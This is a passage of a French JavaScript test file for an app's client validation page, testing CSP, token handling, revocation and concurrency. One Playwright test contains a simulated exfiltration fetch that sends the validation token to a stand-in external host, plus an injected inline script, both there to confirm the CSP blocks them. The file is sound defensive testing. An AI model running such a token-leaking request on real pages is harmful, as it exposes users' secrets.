    assert.equal((await requete(p.base, "GET", "/api/validation", { headers: { ...H, "x-validation": g.jeton, "x-client-simule": "203.0.113.66" } })).status, 429);
    assert.equal((await requete(p.base, "GET", "/api/validation", { headers: { ...H, "x-validation": g.jeton, "x-client-simule": "203.0.113.8" } })).status, 200);
    assert.equal((await o.client(g.jeton)).status, 200, "point d'écoute local non touché");
  } finally { await p.fermer(); await s.arreter(); }
});

// ===========================================================================
// Page du client (navigateur réel, hors ligne)
// ===========================================================================
let playwright = null;
try { playwright = createRequire(import.meta.url)("playwright"); } catch { /* absent : test d'interface ignoré */ }

test("page V-07 : fragment lu puis retiré de l'adresse et de l'historique, jeton envoyé dans X-Validation (jamais dans une URL) ; Valider désactivé tant que le visuel n'est pas affiché", { skip: playwright ? false : "Playwright absent sur cette machine" }, async () => {
  const s = lancer("page");
  const navigateur = await playwright.chromium.launch();
  try {
    const base = await s.pret;
    const o = await outils(base, s);
    const avecImage = await o.soumettre("kora", { sujet: "Avec visuel", image_url: "https://img.example/visuel.jpg" });
    const sansImage = await o.soumettre("kora", { sujet: "Sans visuel", image_url: "" });
    const g = await o.generer();
    const page = await navigateur.newPage();
    const urls = [];
    const enTetes = [];
    // Hors ligne : seul 127.0.0.1 répond ; le visuel externe échoue (non affichable).
    await page.route("**/*", (route) => (new URL(route.request().url()).hostname === "127.0.0.1" ? route.continue() : route.abort()));
    page.on("request", (r) => { urls.push(r.url()); if (r.url().endsWith("/api/validation")) enTetes.push(r.headers()["x-validation"]); });
    await page.goto(`${base}${g.chemin}`);
    await page.locator(".card", { hasText: "Sans visuel" }).waitFor();
    assert.equal(page.url(), `${base}/validation`, "fragment retiré de l'adresse");
    assert.equal(await page.evaluate(() => location.hash), "");
    assert.ok(urls.every((u) => !u.includes(g.jeton.split(".")[2])), "secret jamais dans une URL demandée");
    assert.ok(enTetes.length >= 1 && enTetes.every((v) => v === g.jeton), "jeton envoyé dans X-Validation");
    // L'entrée d'historique a été remplacée (aucune entrée supplémentaire) : un retour arrière
    // ramène à la page vierge d'ouverture, jamais à l'adresse contenant le lien.
    assert.equal(await page.evaluate(() => history.length), 2, "about:blank puis /validation seulement");
    const carteImage = page.locator(".card", { hasText: "Avec visuel" });
    await carteImage.locator("text=Le visuel ne peut pas être affiché").waitFor();
    assert.equal(await carteImage.locator("button.approve").isDisabled(), true, "Valider désactivé : visuel non affiché");
    assert.equal(await page.locator(".card", { hasText: "Sans visuel" }).locator("button.approve").isDisabled(), false);
    // Rechargement de l'onglet : la page fonctionne encore, sans lien dans l'adresse.
    await page.reload();
    await page.locator(".card", { hasText: "Sans visuel" }).waitFor();
    assert.equal(page.url(), `${base}/validation`);
    await page.locator(".card", { hasText: "Sans visuel" }).locator("button.approve").click();
    await page.locator(".card", { hasText: "Sans visuel" }).locator(".badge", { hasText: "Validé" }).waitFor();
    assert.equal((await o.admin("GET", "/api/data/calendar")).json.find((c) => c.id === sansImage).statut, "approuvé");
    assert.equal((await o.admin("GET", "/api/data/calendar")).json.find((c) => c.id === avecImage).statut, "en validation");
    // Lien révoqué : message générique.
    await o.admin("POST", "/api/brand/validation-link/revoke", {});
    await page.reload();
    await page.locator("text=Lien invalide ou expiré").waitFor();
  } finally { await navigateur.close(); await s.arreter(); }
});

// ===========================================================================
// Corrections finales : CSP de /validation, nettoyage du jeton, sérialisation
// ===========================================================================
const CSP_ATTENDUE = "default-src 'none'; script-src 'self'; style-src 'self'; img-src https:; connect-src 'self'; base-uri 'none'; form-action 'none'; frame-ancestors 'none'";

test("CSP V-07 : /validation a sa CSP stricte (aucun script ni style en ligne) ; l'interface administrateur garde la sienne", async () => {
  const s = lancer("csp");
  try {
    const base = await s.pret;
    for (const chemin of ["/validation", "/validation.html"]) {
      const r = await requete(base, "GET", chemin);
      assert.equal(r.status, 200, chemin);
      assert.equal(r.headers["content-security-policy"], CSP_ATTENDUE, chemin);
      const directives = r.headers["content-security-policy"].split("; ");
      for (const d of ["default-src 'none'", "connect-src 'self'", "img-src https:", "base-uri 'none'", "form-action 'none'", "frame-ancestors 'none'", "script-src 'self'"]) assert.ok(directives.includes(d), d);
      assert.ok(!r.headers["content-security-policy"].includes("unsafe-inline") && !r.headers["content-security-policy"].includes("unsafe-eval"));
      // Aucun script ni style en ligne dans la page.
      assert.doesNotMatch(r.texte, /<script(?![^>]*\bsrc=)[^>]*>/i, "aucun script en ligne");
      assert.doesNotMatch(r.texte, /<style|\sstyle=|\son[a-z]+=/i, "aucun style ni gestionnaire en ligne");
      assert.match(r.texte, /<script src="\/validation\.js"><\/script>/);
      assert.match(r.texte, /<link rel="stylesheet" href="\/validation\.css">/);
    }
    // Script et feuille de style : publics (sans session), même origine, sans donnée.
    const js = await requete(base, "GET", "/validation.js");
    assert.equal(js.status, 200);
    assert.match(js.headers["content-type"], /javascript/);
    assert.doesNotMatch(js.texte, /style:|\.style\b|innerHTML|insertAdjacentHTML|eval\(|new Function/, "aucun style posé par le script, aucune injection HTML");
    const css = await requete(base, "GET", "/validation.css");
    assert.equal(css.status, 200);
    assert.match(css.headers["content-type"], /text\/css/);
    // Interface administrateur : CSP inchangée.
    const admin = await requete(base, "GET", "/");
    assert.equal(admin.headers["content-security-policy"], "frame-ancestors 'none'");
  } finally { await s.arreter(); }
});

test("page V-07 : aucune violation CSP dans Chromium ; un fetch vers un domaine externe est bloqué par la CSP (jamais émis)", { skip: playwright ? false : "Playwright absent sur cette machine" }, async () => {
  const s = lancer("csp-navigateur");
  const navigateur = await playwright.chromium.launch();
  try {
    const base = await s.pret;
    const o = await outils(base, s);
    await o.soumettre("kora", { sujet: "Avec visuel", image_url: "https://img.example/visuel.jpg" });
    await o.soumettre("kora", { sujet: "Sans visuel", image_url: "" });
    const g = await o.generer();
    const page = await navigateur.newPage();
    const externes = [];
    const consoleCsp = [];
    await page.route("**/*", (route) => {
      const hote = new URL(route.request().url()).hostname;
      if (hote === "127.0.0.1") return route.continue();
      externes.push(route.request().url());
      return route.abort();
    });
    page.on("console", (m) => { if (/Content Security Policy/i.test(m.text())) consoleCsp.push(m.text()); });
    await page.addInitScript(() => {
      window.__violations = [];
      document.addEventListener("securitypolicyviolation", (e) => window.__violations.push({ directive: e.effectiveDirective, uri: e.blockedURI }));
    });
    await page.goto(`${base}${g.chemin}`);
    await page.locator(".card", { hasText: "Sans visuel" }).waitFor();
    await page.locator(".card", { hasText: "Avec visuel" }).locator("text=Le visuel ne peut pas être affiché").waitFor();
    // Le style de la page est bien appliqué (feuille de même origine chargée).
    assert.equal(await page.locator(".sujet").first().evaluate((n) => getComputedStyle(n).fontWeight), "600");
    assert.deepEqual(await page.evaluate(() => window.__violations), [], "aucune violation pendant l'utilisation normale");
    assert.deepEqual(consoleCsp, []);
    // Exfiltration simulée : refusée par la CSP avant tout envoi.
    const fuite = await page.evaluate(async (jeton) => {
      try { await fetch(`https://exterieur.example.test/fuite?j=${encodeURIComponent(jeton)}`); return "envoyé"; } catch (e) { return `bloqué: ${e.name}`; }
    }, g.jeton);
    assert.match(fuite, /^bloqué/);
    await page.waitForFunction(() => window.__violations.length > 0);
    const violations = await page.evaluate(() => window.__violations);
    assert.ok(violations.some((v) => v.directive === "connect-src" && v.uri.startsWith("https://exterieur.example.test")), JSON.stringify(violations));
    assert.ok(!externes.some((u) => u.includes("exterieur.example.test")), "la requête n'a jamais quitté le navigateur");
    // Script en ligne injecté : refusé.
    await page.evaluate(() => { const sc = document.createElement("script"); sc.textContent = "window.__injecte = true"; document.body.append(sc); });
    assert.equal(await page.evaluate(() => window.__injecte === true), false);
    assert.ok((await page.evaluate(() => window.__violations)).some((v) => v.directive === "script-src-elem"));
  } finally { await navigateur.close(); await s.arreter(); }
});

test("page V-07 : jeton effacé de sessionStorage sur 401, 403 et 410 (chargement et décision) ; message générique ; fragment mal formé jamais gardé", { skip: playwright ? false : "Playwright absent sur cette machine" }, async () => {
  const s = lancer("nettoyage");
  const navigateur = await playwright.chromium.launch();
  try {
    const base = await s.pret;
    const o = await outils(base, s);
    await o.soumettre("kora", { sujet: "Sans visuel", image_url: "" });
    const g = await o.generer();
    const stocke = (page) => page.evaluate(() => sessionStorage.getItem("jurgenita_validation"));
    const ouvrir = async () => {
      const page = await navigateur.newPage();
      await page.route("**/*", (route) => (new URL(route.request().url()).hostname === "127.0.0.1" ? route.continue() : route.abort()));
      await page.goto(`${base}${g.chemin}`);
      await page.locator(".card", { hasText: "Sans visuel" }).waitFor();
      assert.equal(await stocke(page), g.jeton);
      return page;
    };
    const verifierEfface = async (page, cas) => {
      await page.locator("text=Lien invalide ou expiré. Demandez un nouveau lien à votre agence.").waitFor();
      assert.equal(await stocke(page), null, `${cas} : jeton effacé`);
      // Rechargement : plus aucun jeton envoyé.
      const envoyes = [];
      page.on("request", (r) => { if (r.url().endsWith("/api/validation")) envoyes.push(r.headers()["x-validation"]); });
      await page.unroute("**/api/validation");
      await page.reload();
      await page.locator("text=Lien invalide ou expiré").waitFor();
      assert.deepEqual(envoyes, [], `${cas} : aucune requête avec un jeton après le refus`);
      await page.close();
    };
    // 403 et 410 au chargement (réponses simulées dans le navigateur).
    for (const status of [403, 410]) {
      const page = await ouvrir();
      await page.route("**/api/validation", (route) => route.fulfill({ status, contentType: "application/json", body: JSON.stringify({ erreur: "détail serveur à ne pas afficher" }) }));
      await page.reload();
      await verifierEfface(page, `chargement ${status}`);
    }
    // 403 et 410 sur une décision.
    for (const status of [403, 410]) {
      const page = await ouvrir();
      await page.route("**/api/validation", (route) => (route.request().method() === "POST" ? route.fulfill({ status, contentType: "application/json", body: "{}" }) : route.continue()));
      await page.locator(".card", { hasText: "Sans visuel" }).locator("button.approve").click();
      await verifierEfface(page, `décision ${status}`);
    }
    assert.equal((await o.admin("GET", "/api/data/calendar")).json.find((c) => c.sujet === "Sans visuel").statut, "en validation", "aucune décision enregistrée");
    // 401 réel : lien révoqué.
    const page = await ouvrir();
    await o.admin("POST", "/api/brand/validation-link/revoke", {});
    await page.reload();
    await verifierEfface(page, "chargement 401");
    // Fragment mal formé : retiré de l'adresse, jamais conservé ni envoyé.
    const p2 = await navigateur.newPage();
    const envoyes = [];
    p2.on("request", (r) => { if (r.url().endsWith("/api/validation")) envoyes.push(r.url()); });
    await p2.goto(`${base}/validation#pas-un-lien`);
    await p2.locator("text=Lien invalide ou expiré").waitFor();
    assert.equal(p2.url(), `${base}/validation`);
    assert.equal(await stocke(p2), null);
    assert.deepEqual(envoyes, []);
  } finally { await navigateur.close(); await s.arreter(); }
});

// Concurrence déterministe, au niveau du module des marques, dans un processus
// séparé (dossiers temporaires). Le remplacement (rename) et l'effacement
// (unlink) du fichier d'accès sont RALENTIS de 300 ms : sans sérialisation,
// une décision vérifiée pendant ce délai serait écrite après la révocation.
test("concurrence V-07 (déterministe) : décision / révocation / suppression de la marque dans la même file — jamais d'écriture après le point de révocation", async () => {
  const d = path.join(tmp, "file-module");
  fs.mkdirSync(d, { recursive: true });
  const secrets = path.join(d, "s");
  const url = (f) => new URL(`../src/${f}`, import.meta.url).href;
  const script = `
    const fs = (await import("node:fs")).default;
    const path = (await import("node:path")).default;
    const journal = [];
    const dossier = ${JSON.stringify(path.join(secrets, "brands"))} + path.sep;
    const acces = (p) => String(p).startsWith(dossier) && String(p).endsWith(".json");
    const pause = (ms) => new Promise((r) => setTimeout(r, ms));
    // Attente du point de concurrence lui-même (et non d'une durée fixe) :
    // déterministe quelle que soit la vitesse de la machine.
    const atteindre = async (marque) => {
      const limite = Date.now() + 10000;
      while (!journal.includes(marque)) {
        if (Date.now() > limite) throw new Error("point de concurrence jamais atteint : " + marque);
        await pause(5);
      }
    };
    const vraiRename = fs.promises.rename.bind(fs.promises);
    const vraiUnlink = fs.promises.unlink.bind(fs.promises);
    fs.promises.rename = async (a, b) => {
      if (!acces(b)) return vraiRename(a, b);
      journal.push("ecriture-acces:debut"); await pause(300);
      const r = await vraiRename(a, b); journal.push("ecriture-acces:fin"); return r;
    };
    fs.promises.unlink = async (p) => {
      if (!acces(p)) return vraiUnlink(p);
      journal.push("effacement-acces:debut"); await pause(300);
      const r = await vraiUnlink(p); journal.push("effacement-acces:fin"); return r;
    };
    const brands = await import(${JSON.stringify(url("brands.js"))});
    const lienSurDisque = (id) => { try { return Boolean(JSON.parse(fs.readFileSync(dossier + id + ".json", "utf8")).validation_lien); } catch { return false; } };
    const decision = (id, jeton, nom) => brands.sousLienValidation(id, jeton, () => { journal.push(nom + (lienSurDisque(id) ? ":lien-present" : ":LIEN-ABSENT")); return { ok: nom }; });
    const out = {};

    // 1. Révocation commencée (remplacement en cours), puis décision.
    let { jeton } = await brands.genererLienValidation("kora");
    journal.length = 0;
    const rev = brands.revoquerLienValidation("kora");
    await atteindre("ecriture-acces:debut");
    out.ancienneVerification = brands.marqueDuLienValidation(jeton)?.id ?? null; // fenêtre de l'ancien code
    journal.push("decision:demandee");
    const d1 = decision("kora", jeton, "decision");
    out.s1 = { revoque: await rev, decision: await d1, journal: [...journal] };

    // 2. Décision demandée d'abord, puis révocation.
    ({ jeton } = await brands.genererLienValidation("kora"));
    journal.length = 0;
    const d2 = decision("kora", jeton, "decision");
    const rev2 = brands.revoquerLienValidation("kora");
    out.s2 = { decision: await d2, revoque: await rev2, journal: [...journal] };

    // 3. Nouveau lien commencé, puis décision avec l'ancien lien.
    ({ jeton } = await brands.genererLienValidation("kora"));
    journal.length = 0;
    const gen = brands.genererLienValidation("kora");
    await atteindre("ecriture-acces:debut");
    journal.push("decision:demandee");
    const d3 = decision("kora", jeton, "decision");
    const nouveau = await gen;
    out.s3 = { decision: await d3, journal: [...journal], nouveauValide: brands.marqueDuLienValidation(nouveau.jeton)?.id };

    // 4. Suppression de la marque commencée (effacement en cours), puis décision.
    const m = brands.create({ nom: "Marque Fictive Concurrence" });
    ({ jeton } = await brands.genererLienValidation(m.id));
    journal.length = 0;
    const sup = brands.remove(m.id);
    await atteindre("effacement-acces:debut");
    journal.push("decision:demandee");
    const d4 = decision(m.id, jeton, "decision");
    await sup;
    out.s4 = { decision: await d4, journal: [...journal], existe: brands.list().some((b) => b.id === m.id) };

    // 5. Décision demandée d'abord, puis suppression : la décision passe avant.
    const m2 = brands.create({ nom: "Marque Fictive Concurrence 2" });
    ({ jeton } = await brands.genererLienValidation(m2.id));
    journal.length = 0;
    const d5 = decision(m2.id, jeton, "decision");
    const sup2 = brands.remove(m2.id);
    out.s5 = { decision: await d5, journal: (await sup2, [...journal]) };

    // 6. Dix décisions et une révocation lancées ensemble (5 avant, 5 après dans la file).
    ({ jeton } = await brands.genererLienValidation("kora"));
    journal.length = 0;
    const promesses = [];
    for (let i = 0; i < 5; i++) promesses.push(decision("kora", jeton, "d" + i));
    const rev6 = brands.revoquerLienValidation("kora");
    for (let i = 5; i < 10; i++) promesses.push(decision("kora", jeton, "d" + i));
    out.s6 = { resultats: await Promise.all(promesses), revoque: await rev6, journal: [...journal] };
    process.stdout.write(JSON.stringify(out));
  `;
  const r = spawnSync(process.execPath, ["--input-type=module", "-e", script], {
    encoding: "utf8",
    env: { ...process.env, JURGENITA_RUNTIME_DIR: path.join(d, "rt"), JURGENITA_SECRETS_DIR: secrets, JURGENITA_SECRETS_BACKUP_DIR: path.join(d, "sd"), META_ACCESS_TOKEN: "", META_PAGE_ID: "", META_IG_USER_ID: "", LINKEDIN_ACCESS_TOKEN: "", LINKEDIN_ORG_ID: "", JURGENITA_ENV_MARQUE: "" },
  });
  assert.equal(r.status, 0, r.stderr);
  const out = JSON.parse(r.stdout);
  // 1. La fenêtre existait (vérification synchrone : lien encore valide sur disque pendant la révocation)…
  assert.equal(out.ancienneVerification, "kora", "le test est discriminant : sans file, la décision aurait été acceptée");
  // … mais dans la file, la décision attend la fin de la révocation, puis est refusée.
  assert.equal(out.s1.revoque, true);
  assert.equal(out.s1.decision, null);
  assert.deepEqual(out.s1.journal, ["ecriture-acces:debut", "decision:demandee", "ecriture-acces:fin"]);
  // 2. Décision d'abord : entièrement écrite (lien présent sur disque) avant que la révocation ne commence.
  assert.deepEqual(out.s2.decision, { ok: "decision" });
  assert.deepEqual(out.s2.journal, ["decision:lien-present", "ecriture-acces:debut", "ecriture-acces:fin"]);
  // 3. Nouveau lien en cours : l'ancien lien est refusé ; le nouveau fonctionne.
  assert.equal(out.s3.decision, null);
  assert.deepEqual(out.s3.journal, ["ecriture-acces:debut", "decision:demandee", "ecriture-acces:fin"]);
  assert.equal(out.s3.nouveauValide, "kora");
  // 4. Suppression en cours : décision refusée, rien écrit ; la marque n'existe plus.
  assert.equal(out.s4.decision, null);
  assert.equal(out.s4.existe, false);
  assert.deepEqual(out.s4.journal, ["effacement-acces:debut", "decision:demandee", "effacement-acces:fin"]);
  // 5. Décision d'abord, puis suppression.
  assert.deepEqual(out.s5.decision, { ok: "decision" });
  assert.deepEqual(out.s5.journal, ["decision:lien-present", "effacement-acces:debut", "effacement-acces:fin"]);
  // 6. Dix décisions et une révocation : les 5 premières écrites avant le point de révocation, les 5 suivantes refusées.
  assert.equal(out.s6.revoque, true);
  assert.deepEqual(out.s6.resultats, [0, 1, 2, 3, 4].map((i) => ({ ok: `d${i}` })).concat(Array(5).fill(null)));
  assert.deepEqual(out.s6.journal, ["d0:lien-present", "d1:lien-present", "d2:lien-present", "d3:lien-present", "d4:lien-present", "ecriture-acces:debut", "ecriture-acces:fin"]);
  assert.ok(!out.s6.journal.slice(out.s6.journal.indexOf("ecriture-acces:fin")).some((e) => e.startsWith("d")), "aucune écriture après le point de révocation");
});

test("serveur V-07 : dix décisions et une révocation simultanées — chaque décision acceptée est écrite, chaque décision refusée ne laisse aucune trace", async () => {
  const s = lancer("dix-decisions");
  try {
    const base = await s.pret;
    const o = await outils(base, s);
    const ids = [];
    for (let i = 0; i < 10; i++) ids.push(await o.soumettre("kora", { sujet: `Simultané ${i}`, image_url: "" }));
    const g = await o.generer();
    const versions = Object.fromEntries((await o.client(g.jeton)).json.contenus.map((c) => [c.id, c.version]));
    const decisions = ids.map((id) => o.client(g.jeton, { id, version: versions[id], decision: "approuver" }));
    const revocation = o.admin("POST", "/api/brand/validation-link/revoke", {});
    const reponses = await Promise.all(decisions);
    assert.equal((await revocation).json.revoque, true);
    const calendrier = (await o.admin("GET", "/api/data/calendar")).json;
    for (const [i, r] of reponses.entries()) {
      const item = calendrier.find((c) => c.id === ids[i]);
      assert.ok(r.status === 200 || r.status === 401, `décision ${i} : ${r.status}`);
      if (r.status === 200) {
        assert.equal(item.statut, "approuvé", `décision ${i} acceptée et écrite`);
        assert.equal(item.decision_client.decision, "approuver");
      } else {
        assert.deepEqual(r.json, { erreur: "Lien invalide ou expiré" });
        assert.equal(item.statut, "en validation", `décision ${i} refusée : rien écrit`);
        assert.equal(item.decision_client, undefined);
      }
    }
    // Après la révocation, plus aucune décision possible.
    const restant = ids.find((id, i) => reponses[i].status === 401) ?? ids[0];
    assert.equal((await o.client(g.jeton, { id: restant, version: versions[restant], decision: "approuver" })).status, 401);
  } finally { await s.arreter(); }
});
